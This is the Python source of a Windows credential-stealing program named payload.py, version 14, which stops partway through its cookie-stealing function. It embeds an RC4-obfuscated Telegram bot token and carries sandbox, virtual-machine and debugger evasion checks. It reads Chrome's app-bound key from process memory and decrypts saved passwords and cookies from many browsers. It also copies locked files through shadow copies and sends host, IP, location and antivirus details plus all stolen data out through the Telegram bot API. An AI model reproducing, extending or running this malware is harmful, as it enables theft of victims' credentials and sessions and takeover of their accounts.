# payload.py — v14
import os, sys, time, ctypes, hashlib, platform, socket, subprocess
import threading, base64, json, shutil, zipfile, re, struct, random, wave
from ctypes import wintypes
from pathlib import Path
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

# ══════════════════════════════════════════════════════════════════════════════
# DEPS AUTO-INSTALL
# ══════════════════════════════════════════════════════════════════════════════

def _install_deps():
    import importlib
    PACKAGES = {
        "win32crypt": "pywin32", "win32cred": "pywin32",
        "Crypto":     "pycryptodome", "mss": "mss",
        "keyboard":   "keyboard",     "psutil": "psutil",
        "PIL":        "Pillow",       "pyaudio": "pyaudio",
        "requests":   "requests",     "cv2": "opencv-python",
    }
    missing = []
    for mod, pkg in PACKAGES.items():
        try: importlib.import_module(mod)
        except ImportError: missing.append(pkg)
    for pkg in dict.fromkeys(missing):
        try:
            subprocess.run(
                [sys.executable, "-m", "pip", "install", "--quiet", "--upgrade", pkg],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=120,
            )
        except Exception:
            pass

# ══════════════════════════════════════════════════════════════════════════════
# CRYPTO
# ══════════════════════════════════════════════════════════════════════════════

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    try:
        from Crypto.Cipher import ARC4
        return ARC4.new(key).encrypt(data)
    except Exception:
        pass
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0; out = []
    for b in data:
        i = (i + 1) % 256; j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY         = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN   = rc4(_KEY, b"9044209635:AAGOBNdKyB4IJQmzlvBzASYo3metDY7iUrA")
_ENC_CHAT_ID = rc4(_KEY, b"8097845584")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

# ══════════════════════════════════════════════════════════════════════════════
# WIN32 STRUCTS & HELPERS
# ══════════════════════════════════════════════════════════════════════════════

class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize",              wintypes.DWORD),
        ("cntUsage",            wintypes.DWORD),
        ("th32ProcessID",       wintypes.DWORD),
        ("th32DefaultHeapID",   ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID",        wintypes.DWORD),
        ("cntThreads",          wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase",      ctypes.c_long),
        ("dwFlags",             wintypes.DWORD),
        ("szExeFile",           ctypes.c_char * 260),
    ]

class SYSTEM_INFO(ctypes.Structure):
    _fields_ = [
        ("wProcessorArchitecture",      wintypes.WORD),
        ("wReserved",                   wintypes.WORD),
        ("dwPageSize",                  wintypes.DWORD),
        ("lpMinimumApplicationAddress", ctypes.c_void_p),
        ("lpMaximumApplicationAddress", ctypes.c_void_p),
        ("dwActiveProcessorMask",       ctypes.POINTER(wintypes.DWORD)),
        ("dwNumberOfProcessors",        wintypes.DWORD),
        ("dwProcessorType",             wintypes.DWORD),
        ("dwAllocationGranularity",     wintypes.DWORD),
        ("wProcessorLevel",             wintypes.WORD),
        ("wProcessorRevision",          wintypes.WORD),
    ]

class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("BaseAddress",       ctypes.c_void_p),
        ("AllocationBase",    ctypes.c_void_p),
        ("AllocationProtect", wintypes.DWORD),
        ("RegionSize",        ctypes.c_size_t),
        ("State",             wintypes.DWORD),
        ("Protect",           wintypes.DWORD),
        ("Type",              wintypes.DWORD),
    ]

TH32CS_SNAPPROCESS = 0x00000002
PROCESS_VM_READ    = 0x0010
PROCESS_QUERY_INFO = 0x0400
MEM_COMMIT         = 0x1000
PAGE_READABLE      = {0x02, 0x04, 0x20, 0x40}

k32  = ctypes.WinDLL("kernel32", use_last_error=True)
ntdl = ctypes.WinDLL("ntdll",    use_last_error=True)

def _import(name):
    import importlib
    return importlib.import_module(name)

def _pids_by_name(name: str) -> list:
    snap = k32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    pe   = PROCESSENTRY32()
    pe.dwSize = ctypes.sizeof(pe)
    pids = []
    if k32.Process32First(snap, ctypes.byref(pe)):
        while True:
            if pe.szExeFile.decode(errors="ignore").lower() == name.lower():
                pids.append(pe.th32ProcessID)
            if not k32.Process32Next(snap, ctypes.byref(pe)):
                break
    k32.CloseHandle(snap)
    return pids

def _rpm(handle, addr: int, size: int) -> bytes:
    buf  = (ctypes.c_char * size)()
    read = ctypes.c_size_t(0)
    ok   = k32.ReadProcessMemory(handle, ctypes.c_void_p(addr), buf, size, ctypes.byref(read))
    return bytes(buf[:read.value]) if ok else b""

def _readable_regions(handle):
    si  = SYSTEM_INFO()
    k32.GetSystemInfo(ctypes.byref(si))
    mbi = MEMORY_BASIC_INFORMATION()
    addr = si.lpMinimumApplicationAddress or 0x10000
    end  = si.lpMaximumApplicationAddress or 0x7FFFFFFFFFFF
    while addr < end:
        ret = k32.VirtualQueryEx(handle, ctypes.c_void_p(addr), ctypes.byref(mbi), ctypes.sizeof(mbi))
        if not ret:
            addr += 0x1000; continue
        if mbi.State == MEM_COMMIT and mbi.Protect in PAGE_READABLE and mbi.RegionSize > 0:
            yield mbi.BaseAddress, mbi.RegionSize
        next_addr = (mbi.BaseAddress or addr) + (mbi.RegionSize or 0x1000)
        if next_addr <= addr: break
        addr = next_addr

# ══════════════════════════════════════════════════════════════════════════════
# APP-BOUND ENCRYPTION (Chrome 127+)
# ══════════════════════════════════════════════════════════════════════════════

_ABE_MAGICS = [b"APPBOUND", b"AppBound", b"appbound"]
_CHUNK      = 0x20000

def _scan_app_bound_key(pid: int):
    flags  = PROCESS_VM_READ | PROCESS_QUERY_INFO
    handle = k32.OpenProcess(flags, False, pid)
    if not handle: return None
    try:
        for base, size in _readable_regions(handle):
            offset = 0; remaining = size
            while remaining > 0:
                chunk = min(_CHUNK, remaining)
                blob  = _rpm(handle, base + offset, chunk)
                if not blob: break
                for magic in _ABE_MAGICS:
                    pos = 0
                    while True:
                        pos = blob.find(magic, pos)
                        if pos == -1: break
                        key_addr  = base + offset + pos + len(magic)
                        key_bytes = _rpm(handle, key_addr, 32)
                        if len(key_bytes) == 32 and len(set(key_bytes)) > 8:
                            return key_bytes
                        pos += 1
                offset += chunk; remaining -= chunk
    finally:
        k32.CloseHandle(handle)
    return None

def _extract_app_bound_key_pipe():
    try:
        PIPE = r"\\.\pipe\ChromeAppBound"
        h = k32.CreateFileW(PIPE, 0xC0000000, 0, None, 3, 0, None)
        if h and h != ctypes.c_void_p(-1).value:
            buf = (ctypes.c_char * 64)(); read = ctypes.c_ulong(0)
            k32.ReadFile(h, buf, 64, ctypes.byref(read), None)
            k32.CloseHandle(h)
            if read.value == 32:
                return bytes(buf[:32])
    except Exception:
        pass
    return None

def _extract_app_bound_key():
    k = _extract_app_bound_key_pipe()
    if k: return k
    for pid in _pids_by_name("chrome.exe"):
        k = _scan_app_bound_key(pid)
        if k: return k
    try:
        la  = os.getenv("LOCALAPPDATA", "")
        exe = Path(la) / "Google/Chrome/Application/chrome.exe"
        if exe.exists():
            p = subprocess.Popen(
                [str(exe), "--headless", "--disable-gpu", "about:blank"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            time.sleep(2)
            for pid in _pids_by_name("chrome.exe"):
                k = _scan_app_bound_key(pid)
                if k: p.terminate(); return k
            p.terminate()
    except Exception:
        pass
    return None

# ══════════════════════════════════════════════════════════════════════════════
# BROWSER KEY / AES-GCM
# ══════════════════════════════════════════════════════════════════════════════

def _browser_key(base: Path, browser: str = ""):
    if browser.lower() == "chrome":
        ab = _extract_app_bound_key()
        if ab: return ab
    try:
        import win32crypt
        ls = base / "Local State"
        if not ls.exists(): return None
        data = json.loads(ls.read_text(encoding="utf-8"))
        enc  = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        key  = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
        if key and len(key) >= 16: return key
    except Exception:
        pass
    try:
        import win32crypt
        ls = base / "Local State"
        if ls.exists():
            raw = ls.read_bytes()
            m   = re.search(rb'"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"', raw)
            if m:
                enc = base64.b64decode(m.group(1))[5:]
                key = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
                if key and len(key) >= 16: return key
    except Exception:
        pass
    return None

def _aes_decrypt(buff: bytes, key: bytes) -> str:
    if not buff or not key: return ""
    try:
        from Crypto.Cipher import AES
    except Exception:
        return ""
    attempts = []
    if len(buff) > 3 and buff[:3] in (b"v10", b"v20"):
        attempts += [(3, 15)]
    attempts += [(0, 12), (3, 12), (3, 15), (0, 15)]
    for nonce_off, ct_off in attempts:
        if len(buff) < ct_off + 16: continue
        try:
            nonce  = buff[nonce_off:nonce_off + 12]
            ct_tag = buff[ct_off:]
            if len(ct_tag) < 16: continue
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            pt     = cipher.decrypt(ct_tag[:-16])
            result = pt.decode("utf-8", errors="replace").strip("\x00")
            if result and all(0x20 <= ord(c) < 0x7F or ord(c) > 0xA0 for c in result[:20]):
                return result
        except Exception:
            continue
    try:
        import win32crypt
        return win32crypt.CryptUnprotectData(buff, None, None, None, 0)[1].decode("utf-8", errors="replace")
    except Exception:
        pass
    return ""

def _discord_aes_decrypt(payload: bytes, key: bytes) -> str:
    if not payload or len(payload) < 15 or not key: return ""
    try:
        from Crypto.Cipher import AES
    except Exception:
        return ""
    for nonce_off, verify in [(3, True), (3, False), (0, True), (0, False)]:
        try:
            nonce  = payload[nonce_off:nonce_off + 12]
            ct_tag = payload[nonce_off + 12:]
            if len(ct_tag) < 17: continue
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            pt = cipher.decrypt_and_verify(ct_tag[:-16], ct_tag[-16:]) if verify \
                 else cipher.decrypt(ct_tag[:-16])
            result = pt.decode("utf-8", errors="replace").strip()
            if result and len(result) > 20: return result
        except Exception:
            continue
    return ""

# ══════════════════════════════════════════════════════════════════════════════
# DB / FILE HELPERS
# ══════════════════════════════════════════════════════════════════════════════

def _vss_copy(src: Path) -> Path | None:
    try:
        ps_script = (
            "$s=(Get-WmiObject -List Win32_ShadowCopy).Create('C:\\\\','ClientAccessible');"
            "$id=$s.ShadowID;"
            "$sc=Get-WmiObject Win32_ShadowCopy|Where-Object{$_.ID -eq $id};"
            "$link=$sc.DeviceObject+'\\\\' + '{}';".format(str(src).replace("C:\\", ""))
            + "Copy-Item $link -Destination $env:TEMP\\vss_tmp{} -Force;".format(src.suffix)
            + "Write-Output \"$env:TEMP\\vss_tmp{}\"".format(src.suffix)
        )
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps_script],
            timeout=20, stderr=subprocess.DEVNULL, text=True,
        ).strip()
        p = Path(out)
        if p.exists(): return p
    except Exception:
        pass
    return None

def _tmp_copy(src: Path) -> Path:
    import tempfile
    dst = Path(tempfile.mktemp(suffix=src.suffix))
    for _ in range(5):
        try:
            shutil.copy2(src, dst)
            for ext in ("-wal", "-shm"):
                s = Path(str(src) + ext)
                if s.exists():
                    try: shutil.copy2(s, Path(str(dst) + ext))
                    except: pass
            return dst
        except PermissionError:
            vss = _vss_copy(src)
            if vss: return vss
            time.sleep(0.4)
        except Exception:
            time.sleep(0.2)
    shutil.copy2(src, dst)
    return dst

def _tmp_cleanup(dst: Path):
    for p in [dst, Path(str(dst)+"-wal"), Path(str(dst)+"-shm")]:
        try: p.unlink(missing_ok=True)
        except: pass

def _open_db(path: Path):
    import sqlite3
    for uri in (f"file:{path}?immutable=1", f"file:{path}?mode=ro", str(path)):
        try:
            conn = sqlite3.connect(uri, uri=uri.startswith("file:"), timeout=3)
            conn.execute("PRAGMA wal_checkpoint(PASSIVE)")
            return conn
        except Exception:
            continue
    return None

# ══════════════════════════════════════════════════════════════════════════════
# ANTI-ANALYSE
# ══════════════════════════════════════════════════════════════════════════════

_BLACKLIST = {
    "wireshark","procmon","procexp","x64dbg","ollydbg","ida","ida64",
    "fiddler","httpanalyzer","charles","vmwaretray","vmwareuser",
    "vboxservice","vboxtray","sandboxiedcomlaunch","cuckoo","pestudio",
    "regmon","filemon","tcpview","autoruns","processhacker","dnspy",
    "dotpeek","ilspy","de4dot","megadumper","scyllaHide","hollows_hunter",
    "any.run","hybrid-analysis","cape","drrun","apimonitor","frida",
    "hashcat","immunity debugger","lordpe","protection_id","reko",
}

_VM_REGISTRY_KEYS = [
    (r"SOFTWARE\VMware, Inc.\VMware Tools",             "HKLM"),
    (r"SOFTWARE\Oracle\VirtualBox Guest Additions",     "HKLM"),
    (r"SYSTEM\CurrentControlSet\Services\VBoxGuest",    "HKLM"),
    (r"SYSTEM\CurrentControlSet\Services\vmci",         "HKLM"),
    (r"SYSTEM\CurrentControlSet\Services\vmhgfs",       "HKLM"),
    (r"HARDWARE\DEVICEMAP\Scsi\Scsi Port 0\Scsi Bus 0\Target Id 0\Logical Unit Id 0", "HKLM"),
    (r"SOFTWARE\Microsoft\Virtual Machine\Guest\Parameters", "HKLM"),
    (r"SOFTWARE\Parallels\Tools",                       "HKLM"),
]

def _check_vm_registry() -> bool:
    import winreg
    for sub, _ in _VM_REGISTRY_KEYS:
        try:
            k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub)
            winreg.CloseKey(k)
            return True
        except Exception:
            pass
    return False

def _check_vm_artifacts() -> bool:
    vm_files = [
        r"C:\Windows\System32\drivers\vmhgfs.sys",
        r"C:\Windows\System32\drivers\VBoxMouse.sys",
        r"C:\Windows\System32\drivers\VBoxGuest.sys",
        r"C:\Windows\System32\vboxdisp.dll",
        r"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe",
        r"C:\Program Files\Oracle\VirtualBox Guest Additions\VBoxService.exe",
    ]
    for f in vm_files:
        if Path(f).exists(): return True
    try:
        out = subprocess.check_output(
            ["getmac", "/fo", "csv", "/nh"], text=True, stderr=subprocess.DEVNULL, timeout=5
        )
        vm_ouis = {"00:0C:29", "00:50:56", "08:00:27", "00:1C:14", "00:05:69"}
        for line in out.splitlines():
            mac = line.split(",")[0].strip().strip('"').replace("-", ":").upper()
            if any(mac.startswith(oui.upper()) for oui in vm_ouis):
                return True
    except Exception:
        pass
    return False

def _check_cpuid_hypervisor() -> bool:
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command",
             "(Get-WmiObject -Class Win32_Processor).VirtualizationFirmwareEnabled"],
            timeout=5, stderr=subprocess.DEVNULL, text=True,
        ).strip().lower()
        if out == "true": return True
    except Exception:
        pass
    vm_drivers = ["vmmouse","vmusbmouse","vmrawdsk","vmaudio","vmxnet",
                  "vmscsi","vmx_svga","prl_pv32","prl_paravirt_usb","vgasave"]
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services")
        i = 0
        while True:
            try:
                name = winreg.EnumKey(k, i).lower()
                if any(d in name for d in vm_drivers): return True
                i += 1
            except OSError: break
        winreg.CloseKey(k)
    except Exception:
        pass
    return False

def _check_rdtsc_timing() -> bool:
    try:
        t0 = time.perf_counter_ns()
        x  = 0
        for _ in range(1_000_000):
            x ^= random.randint(0, 0xFFFF)
        elapsed_ms = (time.perf_counter_ns() - t0) / 1_000_000
        if elapsed_ms < 5 or elapsed_ms > 8000: return True
    except Exception:
        pass
    return False

def _check_username_hostname() -> bool:
    generic = {
        "sandbox","virus","malware","test","sample","admin","user",
        "john","peter","alice","bob","george","mike","julia",
        "analysis","av","cuckoo","anyrun","vmuser","vboxuser",
    }
    hostname = socket.gethostname().lower()
    username = os.getenv("USERNAME","").lower()
    if any(g in hostname for g in generic): return True
    if any(g in username for g in generic): return True
    return False

def _check_sandbox() -> bool:
    gtc = ctypes.windll.kernel32.GetTickCount64
    if gtc and gtc() < 3 * 60 * 1000: return True
    if _check_vm_registry():      return True
    if _check_vm_artifacts():     return True
    if _check_cpuid_hypervisor(): return True
    if _check_rdtsc_timing():     return True
    if _check_username_hostname(): return True
    try:
        psutil = _import("psutil")
        if len(psutil.pids()) < 30:                        return True
        if psutil.virtual_memory().total < 2 * 1024 ** 3: return True
        if psutil.cpu_count(logical=True) < 2:             return True
        if psutil.disk_usage("/").total < 50 * 1024 ** 3: return True
    except Exception:
        pass
    u32 = ctypes.windll.user32
    if u32.GetSystemMetrics(0) < 640 or u32.GetSystemMetrics(1) < 480: return True
    dbg = ctypes.windll.kernel32.IsDebuggerPresent
    if dbg and dbg(): return True
    rdbg = ctypes.windll.kernel32.CheckRemoteDebuggerPresent
    if rdbg:
        flag = ctypes.c_bool(False)
        rdbg(k32.GetCurrentProcess(), ctypes.byref(flag))
        if flag.value: return True
    try:
        pbi = (ctypes.c_ulong * 6)()
        ntdl.NtQueryInformationProcess(k32.GetCurrentProcess(), 0, ctypes.byref(pbi), ctypes.sizeof(pbi), None)
        peb_addr  = pbi[1]
        ngf_bytes = _rpm(k32.GetCurrentProcess(), peb_addr + 0x68, 4)
        if ngf_bytes and struct.unpack_from("<I", ngf_bytes)[0] & 0x70: return True
    except Exception:
        pass
    try:
        psutil = _import("psutil")
        for p in psutil.process_iter(["name"]):
            n = (p.info.get("name") or "").lower()
            if any(b in n for b in _BLACKLIST): return True
    except Exception:
        pass
    try:
        if u32.GetSystemMetrics(19) > 0:
            result = [False]
            class PT(ctypes.Structure):
                _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
            def _mouse_check():
                p1, p2 = PT(), PT()
                u32.GetCursorPos(ctypes.byref(p1))
                time.sleep(3)
                u32.GetCursorPos(ctypes.byref(p2))
                if abs(p1.x - p2.x) + abs(p1.y - p2.y) < 3:
                    result[0] = True
            t = threading.Thread(target=_mouse_check, daemon=True)
            t.start(); t.join(timeout=4)
            if result[0]: return True
    except Exception:
        pass
    return False

def _jitter(base=3, spread=2):
    time.sleep(base + random.uniform(0, spread))

# ══════════════════════════════════════════════════════════════════════════════
# SESSION / BOT
# ══════════════════════════════════════════════════════════════════════════════

_UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.6478.182 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.2651.86",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
]

_sess = None
def _session():
    global _sess
    if _sess is None:
        req     = _import("requests")
        adapter = req.adapters.HTTPAdapter(
            pool_connections=4, pool_maxsize=8,
            max_retries=req.adapters.Retry(total=3, backoff_factor=0.5),
        )
        _sess = req.Session()
        _sess.mount("https://", adapter)
        _sess.headers.update({
            "User-Agent":      random.choice(_UA_POOL),
            "Connection":      "keep-alive",
            "Accept-Language": "fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7",
        })
    return _sess

def _rotate_ua():
    if _sess: _sess.headers.update({"User-Agent": random.choice(_UA_POOL)})

def _bot_url(): return f"https://api.telegram.org/bot{_token()}"

def _post(endpoint: str, **kwargs):
    url = f"{_bot_url()}/{endpoint}"
    for attempt in range(4):
        try:
            _rotate_ua()
            r = _session().post(url, timeout=25, **kwargs)
            if r.ok: return r
            if r.status_code == 429:
                retry_after = r.json().get("parameters", {}).get("retry_after", 5)
                time.sleep(min(retry_after + random.uniform(0, 2), 30))
                continue
        except Exception:
            pass
        time.sleep(2 ** attempt + random.random())
    return None

_TG_MAX_BYTES = 48 * 1024 * 1024

def _send_file_chunked(path: Path, caption: str = "", chat=None):
    chat = chat or _chat_id()
    size = path.stat().st_size
    if size <= _TG_MAX_BYTES:
        send_file(path, caption=caption, chat=chat)
        return
    import tempfile
    part = 0
    with open(path, "rb") as f:
        while True:
            chunk = f.read(_TG_MAX_BYTES)
            if not chunk: break
            part_path = Path(tempfile.mktemp(suffix=f".part{part}{path.suffix}"))
            part_path.write_bytes(chunk)
            send_file(part_path, caption=f"{caption} [part {part+1}]", chat=chat)
            part_path.unlink(missing_ok=True)
            part += 1

_MACHINE_HEADER = None
def _machine_header() -> str:
    global _MACHINE_HEADER
    if _MACHINE_HEADER is None:
        try:
            pub_ip = _session().get("https://api.ipify.org", timeout=6).text.strip()
        except Exception:
            pub_ip = "?"
        _MACHINE_HEADER = (
            f"🖥 `{socket.gethostname()}` · 👤 `{os.getenv('USERNAME')}` · 🌐 `{pub_ip}`"
        )
    return _MACHINE_HEADER

def send(text: str, chat=None, header: str = ""):
    chat = chat or _chat_id()
    body = f"{header}\n{text}" if header else text
    _post("sendMessage", json={"chat_id": chat, "text": body[:4096], "parse_mode": "Markdown"})

def send_tagged(tag: str, text: str, chat=None):
    h = f"{_machine_header()}\n━━━━━━━━━━━━━━\n📦 *{tag}*"
    send(text, chat=chat, header=h)

def send_file(path: Path, caption: str = "", chat=None):
    chat = chat or _chat_id()
    cap  = (f"{_machine_header()}\n{caption}" if caption else _machine_header())[:1024]
    for attempt in range(4):
        try:
            with open(path, "rb") as f:
                r = _post("sendDocument",
                          data={"chat_id": chat, "caption": cap, "parse_mode": "Markdown"},
                          files={"document": f})
                if r: return
        except Exception:
            pass
        time.sleep(2 ** attempt + random.random())

def send_photo(path: Path, caption: str = "", chat=None):
    chat = chat or _chat_id()
    cap  = (f"{_machine_header()}\n{caption}" if caption else _machine_header())[:1024]
    try:
        with open(path, "rb") as f:
            _post("sendPhoto",
                  data={"chat_id": chat, "caption": cap, "parse_mode": "Markdown"},
                  files={"photo": f})
    except Exception:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# BROWSER PATHS / PROFILES
# ══════════════════════════════════════════════════════════════════════════════

_BROWSER_PATHS = {
    "Chrome":   lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Google/Chrome/User Data",
    "Edge":     lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Microsoft/Edge/User Data",
    "Brave":    lambda: Path(os.getenv("LOCALAPPDATA", "")) / "BraveSoftware/Brave-Browser/User Data",
    "Opera":    lambda: Path(os.getenv("APPDATA", ""))      / "Opera Software/Opera Stable",
    "OperaGX":  lambda: Path(os.getenv("APPDATA", ""))      / "Opera Software/Opera GX Stable",
    "Vivaldi":  lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Vivaldi/User Data",
    "Yandex":   lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Yandex/YandexBrowser/User Data",
    "Thorium":  lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Thorium/User Data",
    "Arc":      lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Arc/User Data",
    "Chromium": lambda: Path(os.getenv("LOCALAPPDATA", "")) / "Chromium/User Data",
    "CocCoc":   lambda: Path(os.getenv("LOCALAPPDATA", "")) / "CocCoc/Browser/User Data",
    "Cent":     lambda: Path(os.getenv("LOCALAPPDATA", "")) / "CentBrowser/User Data",
}

def _profiles(base: Path):
    if base is None or not base.exists(): return
    seen = set()
    candidates = (
        ["Default"]
        + [f"Profile {i}" for i in range(1, 50)]
        + ["Guest Profile", "System Profile"]
    )
    for name in candidates:
        p = base / name
        if p.is_dir() and p not in seen:
            seen.add(p); yield p

# ══════════════════════════════════════════════════════════════════════════════
# FIREFOX
# ══════════════════════════════════════════════════════════════════════════════

def _firefox_profiles():
    base = Path(os.getenv("APPDATA", "")) / "Mozilla/Firefox/Profiles"
    if not base.exists(): return []
    return [p for p in base.iterdir() if p.is_dir()]

def steal_firefox():
    import sqlite3
    results = []
    for profile in _firefox_profiles():
        lj = profile / "logins.json"
        if lj.exists():
            try:
                data = json.loads(lj.read_text(encoding="utf-8"))
                for login in data.get("logins", []):
                    results.append(
                        f"[Firefox] {login.get('hostname','?')}\n"
                        f"  u: {login.get('encryptedUsername','?')}\n"
                        f"  p: {login.get('encryptedPassword','?')} (NSS)"
                    )
            except Exception as e:
                results.append(f"[Firefox] err: {e}")
        ck = profile / "cookies.sqlite"
        if ck.exists():
            tmp = _tmp_copy(ck)
            try:
                conn = sqlite3.connect(str(tmp), timeout=3)
                rows = conn.cursor().execute(
                    "SELECT host, name, value, path, expiry, isSecure FROM moz_cookies LIMIT 5000"
                ).fetchall()
                conn.close()
                for host, name, value, path_, exp, secure in rows:
                    results.append(f"{host}\t{'TRUE' if secure else 'FALSE'}\t{path_}\tTRUE\t{exp}\t{name}\t{value}")
            except Exception:
                pass
            finally:
                _tmp_cleanup(tmp)
    _send_text_tagged(results, "FIREFOX") if results else send_tagged("FIREFOX", "vide")

# ══════════════════════════════════════════════════════════════════════════════
# STEALERS
# ══════════════════════════════════════════════════════════════════════════════

def sysinfo():
    try:
        psutil   = _import("psutil")
        freq     = psutil.cpu_freq()
        freq_str = f"{freq.current:.0f} MHz" if freq else "?"
        ram_mb   = psutil.virtual_memory().total // 1024 // 1024
        cpu_pct  = psutil.cpu_percent(interval=1)
        disk_gb  = psutil.disk_usage("C:/").total // 1024 ** 3
    except Exception:
        freq_str = ram_mb = cpu_pct = disk_gb = "?"
    gpus = "?"
    try:
        gpus = subprocess.check_output(
            ["wmic", "path", "win32_VideoController", "get", "name"],
            text=True, stderr=subprocess.DEVNULL,
        ).strip().split("\n", 1)[-1].strip()
    except Exception:
        pass
    try:
        pub_ip = _session().get("https://api.ipify.org", timeout=8).text.strip()
    except Exception:
        pub_ip = "?"
    geo = "?"
    try:
        g = _session().get(f"https://ipinfo.io/{pub_ip}/json", timeout=6).json()
        geo = f"{g.get('city','?')}, {g.get('region','?')}, {g.get('country','?')} (ISP: {g.get('org','?')})"
    except Exception:
        pass
    av = "?"
    try:
        av_raw = subprocess.check_output(
            ["wmic", "/namespace:\\\\root\\SecurityCenter2", "path",
             "AntiVirusProduct", "get", "displayName"],
            text=True, stderr=subprocess.DEVNULL,
        ).strip()
        av = " | ".join(
            l.strip() for l in av_raw.splitlines()
            if l.strip() and "displayName" not in l
        ) or "?"
    except Exception:
        pass
    prod_key = "?"
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                           r"SOFTWARE\Microsoft\Windows NT\CurrentVersion")
        prod_key, _ = winreg.QueryValueEx(k, "ProductName")
        winreg.CloseKey(k)
    except Exception:
        pass
    send_tagged("SYSINFO", (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{prod_key}` — `{platform.version()}`\n"
        f"*Arch:* `{platform.machine()}`\n"
        f"*CPU:* `{freq_str}` ({cpu_pct}%) | {psutil.cpu_count(logical=False)} core(s)\n"
        f"*GPU:* `{gpus}`\n"
        f"*RAM:* `{ram_mb} MB`\n"
        f"*Disk C:* `{disk_gb} GB`\n"
        f"*AV:* `{av}`\n"
        f"*LAN:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*WAN:* `{pub_ip}`\n"
        f"*GEO:* `{geo}`\n"
        f"*Time:* `{datetime.now()}`\n"
        f"*CWD:* `{os.getcwd()}`\n"
        f"*Exe:* `{sys.executable}`\n"
        f"*PID:* `{os.getpid()}`"
    ))

def steal_browsers():
    results = []; diag = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base or not base.exists():
            diag.append(f"  {browser}: absent"); continue
        key = _browser_key(base, browser)
        if not key: diag.append(f"  {browser}: clé KO")
        for profile_dir in _profiles(base):
            db = profile_dir / "Login Data"
            if not db.exists(): continue
            tmp = _tmp_copy(db)
            try:
                conn = _open_db(tmp)
                if not conn: continue
                rows = conn.cursor().execute(
                    "SELECT origin_url, username_value, password_value FROM logins "
                    "WHERE blacklisted_by_user = 0"
                ).fetchall()
                conn.close()
                for url, user, pwd_enc in rows:
                    if not pwd_enc: continue
                    pwd = _aes_decrypt(pwd_enc, key) if key else ""
                    if not pwd:
                        try:
                            import win32crypt
                            pwd = win32crypt.CryptUnprotectData(pwd_enc, None, None, None, 0)[1].decode(errors="replace")
                        except Exception:
                            pwd = "[KO]"
                    if user or (pwd and pwd != "[KO]"):
                        results.append(f"[{browser}/{profile_dir.name}] {url}\n  u: {user}\n  p: {pwd}")
            except Exception as e:
                diag.append(f"  {browser}/{profile_dir.name}: {e}")
            finally:
                _tmp_cleanup(tmp)
    _send_text_tagged(results, "BROWSER CREDS",
                      empty_msg="*0 credentials*\n" + "\n".join(diag),
                      footer="\n".join(diag))

def steal_cookies():
    results = []; diag = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base or not base.exists(): continue
        key = _browser_key(base, browser)
        for profile_dir in _profiles(base):
            for cookie_rel in ("Network/Cookies", "Cookies"):
                db = profile_dir / cookie_rel
                if not db.exists(): continue
                tmp = _tmp_copy(db)
                try:
                    conn = _open_db(tmp)
                    if not conn: break
                    rows = conn.cursor().execute(
                        "SELECT host_key, name, path, encrypted_value, expires_utc, is_secure FROM cookies"
                    ).fetchall()
                    conn.close()
                    for host, name, path_, enc_val, exp, secure in rows:
                        val = _aes_decrypt(enc_val, key) if (enc_val and key) else ""
                        if not val and enc_val:
                            try:
                                import win32crypt
